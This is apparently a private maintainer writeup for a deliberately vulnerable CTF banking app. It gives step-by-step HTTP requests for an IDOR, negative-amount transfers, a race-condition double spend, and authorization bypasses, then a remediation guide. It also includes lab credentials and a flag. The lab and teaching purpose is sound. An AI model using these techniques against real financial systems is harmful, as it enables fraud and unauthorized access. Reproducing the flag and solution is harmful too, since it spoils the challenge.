# BLACK LEDGER — Official Private Challenge Writeup

> **CONFIDENTIAL — CHALLENGE MAINTAINER / AUTHOR USE ONLY**
> Do not distribute this file to participants or merge it into `README.md`.

---

## 1. Challenge Overview

**BLACK LEDGER** is an intentionally vulnerable simulated corporate treasury and financial management web application. Participants begin with a standard low-privilege corporate user account (`alex.mercer@blackledger.local`) and must chain five interconnected vulnerabilities across authorization boundaries, business logic, database concurrency, and transaction state management to reach the hidden **Ghost Account** (`BL-GHOST-0099`) and retrieve the deterministic installation flag (`BLACKLEDGER{...}`).

### Exploitation Chain Summary
1. **Stage 1 (IDOR / BOLA):** Legacy detail endpoints (`GET /api/v1/accounts/{account_id}` and `GET /api/v1/transactions/{transaction_id}`) omit object-level ownership checks, exposing Restricted Audit Account `4` (`BL-AUD-4091`) and Transaction `14` (`TX-AUD-4091-14`).
2. **Stage 2 (Business Logic Flaw):** `POST /api/v1/transfers` relies on client-side positive-amount checks while only rejecting `amount == 0` on the backend, allowing negative transfers and revealing `execution_mode: "pending"` + `POST /api/v1/transfers/process`.
3. **Stage 3 (Race Condition):** `POST /api/v1/transfers/process` reads pending transactions without `SELECT ... FOR UPDATE` or atomic conditional updates, enabling concurrent requests to double-execute a pending transfer and trigger a `reconciliation_records` mismatch.
4. **Stage 4 (Transaction Manipulation / State Inconsistency):** `PATCH /api/v1/transactions/{transaction_id}/status` omits role-based authorization and allows a `completed -> reversed` transition on a mismatched transaction while preserving historical `ledger_entries`, escalating the discrepancy and returning `ghost_ref` (`GHOST-TX-9901`).
5. **Stage 5 (Ghost Transaction & Flag Verification):** `GET /api/v1/ledger/ghost-record?ref=GHOST-TX-9901` enforces completion of Stages 1–4 and the discovered `ghost_ref` but omits the `internal_service` role check, revealing the Ghost Account transaction and the deterministic `BLACKLEDGER{...}` flag, which is validated server-side via `POST /api/v1/challenge/submit-flag`.

---

## 2. Initial Application State & Test Credentials

After running `.\scripts\setup.ps1` or `.\scripts\reset_challenge.ps1`:
- **Participant Account (`user_id=2`, `role: "user"`):**
  - **Email:** `alex.mercer@blackledger.local`
  - **Password:** `Mercer#Ledger2026`
  - **Owned Accounts:**
    - `id=2` (`BL-CHK-1002`, Corporate Checking, `$12,500.00`)
    - `id=3` (`BL-SAV-1003`, Liquidity Reserve, `$45,000.00`)
- **Restricted Auditor Account (`user_id=3`, `role: "auditor"`):**
  - `id=4` (`BL-AUD-4091`, Audit Escrows, `$185,000.00`, `status: "restricted"`)
- **Hidden Ghost Account (`user_id=4`, `role: "internal_service"`):**
  - `id=99` (`BL-GHOST-0099`, Unallocated Clearing, `$9,999,999.00`, `is_ghost: true`)
  - Protected Ghost Transaction `id=999` (`reference_id: "GHOST-TX-9901"`)

---

## 3. Tools Required

- Modern Web Browser + Developer Tools (Network & Console)
- Burp Suite Community Edition (HTTP interception, Repeater, parallel single-packet / group send) or `curl` / Python `httpx`
- FastAPI OpenAPI UI (`http://127.0.0.1:8000/api/docs`)

---

## 4. Initial Access & Reconnaissance

### Step 1 — Login
Navigate to `http://127.0.0.1:5173/login` and sign in with `alex.mercer@blackledger.local` / `Mercer#Ledger2026`.

![BLACK LEDGER Login Page](images/step-01-login.png)
*Figure 1: BLACK LEDGER corporate login screen (`http://127.0.0.1:5173/login`).*

### Step 2 — Dashboard Inspection
Upon login, the Treasury Overview displays `$57,500.00` consolidated balance across `BL-CHK-1002` and `BL-SAV-1003`, along with recent transactions (`TX-2026-1001` through `TX-2026-1003`) and recent audit activity.

![BLACK LEDGER Treasury Overview Dashboard](images/step-02-dashboard.png)
*Figure 2: Authenticated Treasury Overview showing Alex Mercer's accounts and recent activity.*

### Step 3 — API Reconnaissance
Inspecting browser network traffic and FastAPI's OpenAPI specification (`http://127.0.0.1:8000/api/docs` or `/api/openapi.json`) reveals that while the React UI calls `/api/v1/accounts/{account_id}/summary` and `/api/v1/transactions/{transaction_id}/detail`, additional endpoints exist:
- `GET /api/v1/accounts/{account_id}`
- `GET /api/v1/transactions/{transaction_id}`
- `POST /api/v1/transfers`
- `POST /api/v1/transfers/process`
- `PATCH /api/v1/transactions/{transaction_id}/status`
- `GET /api/v1/ledger/ghost-record`
- `POST /api/v1/challenge/submit-flag`

![OpenAPI / Swagger UI Reconnaissance](images/step-03-reconnaissance.png)
*Figure 3: FastAPI OpenAPI documentation (`http://127.0.0.1:8000/api/docs`) exposing the full API surface.*

---

## 5. Stage 1 — The Forgotten Account (IDOR / BOLA)

### Vulnerability Details
- **Endpoints:**
  - `GET /api/v1/accounts/{account_id}` (`app/api/accounts.py` → `app/services/challenge_service.py :: get_account_by_id_vulnerable`)
  - `GET /api/v1/transactions/{transaction_id}` (`app/api/transactions.py` → `app/services/challenge_service.py :: get_transaction_by_id_vulnerable`)
- **Authentication:** Valid JWT required (`get_current_user`).
- **Root Cause:** Both legacy endpoints query by primary key without checking `Account.user_id == current_user.id` (whereas `/accounts/{id}/summary` and `/transactions/{id}/detail` strictly enforce ownership and return `403 Forbidden`). Ghost records (`id=99`, `id=999`) are excluded (`404 Not Found`).

### Reproducible Requests & Expected Responses
```http
GET /api/v1/accounts/4 HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
```
**Response (`200 OK`):**
```json
{
  "id": 4,
  "user_id": 3,
  "account_number": "BL-AUD-4091",
  "account_name": "Audit Escrows",
  "account_type": "escrow",
  "currency": "USD",
  "balance": "185000.00",
  "status": "restricted",
  "internal_memo": "Restricted audit reserve. Flagged settlement discrepancy under review: see transaction_id=14."
}
```

Following the clue to `GET /api/v1/transactions/14`:
```http
GET /api/v1/transactions/14 HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
```
**Response (`200 OK`):**
```json
{
  "id": 14,
  "reference_id": "TX-AUD-4091-14",
  "source_account_id": 4,
  "destination_account_id": 1,
  "amount": "1200.00",
  "status": "completed",
  "audit_metadata": "Legacy transfer gateway note: POST /api/v1/transfers supports execution_mode='pending' for deferred settlement and relies on client-side positive amount validation."
}
```

![Stage 1 IDOR Response](images/step-04-idor.png)
*Figure 4: Executing `GET /api/v1/accounts/4` returns the restricted `BL-AUD-4091` account and internal memo.*

### Intermediate Clue Unlocked
`audit_metadata` reveals that `POST /api/v1/transfers` supports `execution_mode='pending'` and lacks server-side positive amount enforcement. `challenge_progress.stage_1_completed` is marked `true`.

---

## 6. Stage 2 — The Broken Transfer (Business Logic Flaw)

### Vulnerability Details
- **Endpoint:** `POST /api/v1/transfers` (`app/api/transfers.py` → `app/services/banking_service.py :: execute_standard_transfer`)
- **Authentication & Ownership:** Valid JWT required; `source_account.user_id == current_user.id` is enforced.
- **Root Cause:** The React frontend enforces `amount > 0`, but the backend only validates `amount != 0` and `source.balance >= payload.amount`. For any negative amount (e.g., `-2500.00`), `12500.00 < -2500.00` evaluates to `False`, so `source.balance -= (-2500.00)` **credits** the caller's account and `dest.balance += (-2500.00)` **debits** the destination account.

### Reproducible Request & Expected Response
```http
POST /api/v1/transfers HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
Content-Type: application/json

{
  "source_account_id": 2,
  "destination_account_id": 4,
  "amount": "-2500.00",
  "description": "Adjustment entry"
}
```
**Response (`201 Created`):**
Returns `status: "completed"`, `amount: "-2500.00"`, and:
```json
"settlement_info": "Deferred settlement endpoint available at POST /api/v1/transfers/process for execution_mode='pending'."
```

![Stage 2 Broken Transfer](images/step-05-broken-transfer.png)
*Figure 5: `POST /api/v1/transfers` accepting a negative amount (`-2500.00`) and returning `201 Created` with the Stage 3 settlement hint.*

### Intermediate Clue Unlocked
`challenge_progress.stage_2_completed` is marked `true`, and `settlement_info` directs attention to `POST /api/v1/transfers/process` with `execution_mode: "pending"`.

---

## 7. Stage 3 — Double Execution (Race Condition)

### Vulnerability Details
- **Endpoint:** `POST /api/v1/transfers/process` (`app/api/transfers.py` → `app/services/banking_service.py :: process_pending_transfer`)
- **Authentication & Ownership:** Valid JWT required; `source_account.user_id == current_user.id` enforced.
- **Root Cause:** Reads `Transaction` with a non-locking `SELECT` (no `SELECT ... FOR UPDATE`, no atomic `WHERE status = 'pending'` update) and applies relative SQL updates (`Account.balance - tx.amount`, `Account.balance + tx.amount`) under PostgreSQL `READ COMMITTED`.

### How to Reproduce the Race Condition
1. Queue a pending transfer:
   ```http
   POST /api/v1/transfers HTTP/1.1
   Authorization: Bearer <JWT>
   Content-Type: application/json

   {
     "source_account_id": 2,
     "destination_account_id": 3,
     "amount": "300.00",
     "execution_mode": "pending",
     "description": "Concurrent settlement test"
   }
   ```
   Note the returned `id` (e.g., `1001`).
2. Send two simultaneous `POST /api/v1/transfers/process` requests with `{"transaction_id": 1001}` using Burp Repeater ("Send group in parallel") or two concurrent threads/workers.
3. Both requests return `200 OK` with `status: "completed"`. Account `2` is debited twice (`-$600.00`), Account `3` is credited twice (`+$600.00`), **4 `ledger_entries`** are inserted instead of 2, and a `reconciliation_records` entry with `status: "mismatch"` is created.

![Stage 3 Reconciliation Mismatch](images/step-06-race-condition.png)
*Figure 6: BLACK LEDGER Reconciliation UI (`http://127.0.0.1:5173/reconciliation`) displaying the `Mismatch` record (`$300.00` discrepancy) on `TX-1001`.*

### Intermediate Clue Unlocked
The mismatch record notes:
`Duplicate ledger execution (4 entries) detected on transaction 1001. Status override available at PATCH /api/v1/transactions/1001/status.`
`challenge_progress.stage_3_completed` is marked `true`.

---

## 8. Stage 4 — The Reconciliation Error (Transaction Manipulation)

### Vulnerability Details
- **Endpoint:** `PATCH /api/v1/transactions/{transaction_id}/status` (`app/api/transactions.py` → `app/services/reconciliation_service.py :: override_transaction_status`)
- **Authentication & Ownership:** Valid JWT required; caller must own `source_account` or `destination_account`.
- **Root Cause:**
  1. Missing role-based authorization (`admin`/`auditor` check omitted, allowing standard `"user"` access).
  2. Weak state-transition rule allows `completed -> reversed` when a Stage 3 `mismatch` reconciliation record exists, without deleting or rewriting historical `ledger_entries`.

### Reproducible Request & Expected Response
```http
PATCH /api/v1/transactions/1001/status HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
Content-Type: application/json

{
  "status": "reversed",
  "reason": "Reconciliation discrepancy"
}
```
**Response (`200 OK`):**
```json
{
  "transaction_id": 1001,
  "reference_id": "TX-...",
  "previous_status": "completed",
  "status": "reversed",
  "reconciliation_status": "discrepancy_escalated",
  "ghost_ref": "GHOST-TX-9901",
  "ledger_endpoint": "/api/v1/ledger/ghost-record",
  "ledger_entries_preserved": 4
}
```

![Stage 4 Transaction Status Override](images/step-07-reconciliation.png)
*Figure 7: `PATCH /api/v1/transactions/1001/status` escalating the discrepancy and returning `ghost_ref: "GHOST-TX-9901"`.*

### Intermediate Clue Unlocked
`challenge_progress.stage_4_completed` is marked `true`, `discovered_ghost_ref` is set to `GHOST-TX-9901`, and the response reveals `/api/v1/ledger/ghost-record`.

---

## 9. Stage 5 — The Ghost Transaction & Final Flag Submission

### Vulnerability Details
- **Endpoints:**
  - `GET /api/v1/ledger/ghost-record?ref=GHOST-TX-9901`
  - `POST /api/v1/challenge/submit-flag`
- **Root Cause:** `get_ghost_record` (`app/services/challenge_service.py`) verifies JWT authentication, completion of Stages 1–4 in `challenge_progress`, and an exact match on `ghost_ref`, **but omits `current_user.role == "internal_service"`**.

### Retrieving the Ghost Record
```http
GET /api/v1/ledger/ghost-record?ref=GHOST-TX-9901 HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
```
**Response (`200 OK`):**
```json
{
  "account_number": "BL-GHOST-0099",
  "account_name": "Unallocated Clearing",
  "transaction_id": 999,
  "reference_id": "GHOST-TX-9901",
  "amount": "133700.00",
  "currency": "USD",
  "status": "completed",
  "description": "Shadow Clearing Settlement",
  "flag": "BLACKLEDGER{ded208d1c29068df1a9d8fb7}",
  "created_at": "..."
}
```
*(Note: The flag value is generated deterministically per installation using `HMAC-SHA256(SECRET_KEY, "blackledger-ghost-flag:" + CHALLENGE_SEED_ID)`.)*

![Stage 5 Ghost Account Record](images/step-08-ghost-account.png)
*Figure 8: `GET /api/v1/ledger/ghost-record?ref=GHOST-TX-9901` disclosing the Ghost Account (`BL-GHOST-0099`) and final flag.*

### Submitting the Final Flag
```http
POST /api/v1/challenge/submit-flag HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <JWT>
Content-Type: application/json

{
  "flag": "BLACKLEDGER{ded208d1c29068df1a9d8fb7}"
}
```
**Response (`200 OK`):**
```json
{
  "status": "verified",
  "stage_5_completed": true,
  "challenge_completed": true,
  "completed_at": "2026-12-13T18:31:25.513698Z"
}
```

![Final Flag Verification](images/step-09-final-flag.png)
*Figure 9: Server-side flag verification via `POST /api/v1/challenge/submit-flag` confirming full challenge completion.*

---

## 10. Resetting & Replaying the Challenge

To restore the database, balances, transactions, and `challenge_progress` to the initial seeded state:
```powershell
.\scripts\reset_challenge.ps1
```

---

## 11. Defensive Remediation Guide

1. **Stage 1 (IDOR / BOLA):**
   - Enforce object-level ownership checks (`Account.user_id == current_user.id` and `source/destination` ownership) in every data-access service function, or remove legacy unguarded endpoints.
2. **Stage 2 (Business Logic Flaw):**
   - Enforce `amount > Decimal("0.00")` both in Pydantic request schemas (`Field(gt=0)`) and in server-side domain validation; never trust client-side validation.
3. **Stage 3 (Race Condition):**
   - Acquire row-level locks (`SELECT ... FOR UPDATE`) on the `Transaction` and `Account` rows, or perform an atomic conditional update (`UPDATE transactions SET status = 'processing' WHERE id = :id AND status = 'pending' RETURNING id`) before applying balance mutations and inserting `ledger_entries`.
4. **Stage 4 (Transaction Manipulation / State Machine):**
   - Enforce strict role-based access control (`current_user.role in {"admin", "auditor"}`) on administrative status-override endpoints, and disallow `completed -> reversed` transitions without generating compensating reversal `ledger_entries` and resolving the reconciliation lock.
5. **Stage 5 (Broken Function-Level Authorization):**
   - Enforce `current_user.role == "internal_service"` (or mTLS/service-account credentials) on internal clearing endpoints such as `/api/v1/ledger/ghost-record`, and never rely solely on workflow state or obscure reference IDs for authorization.
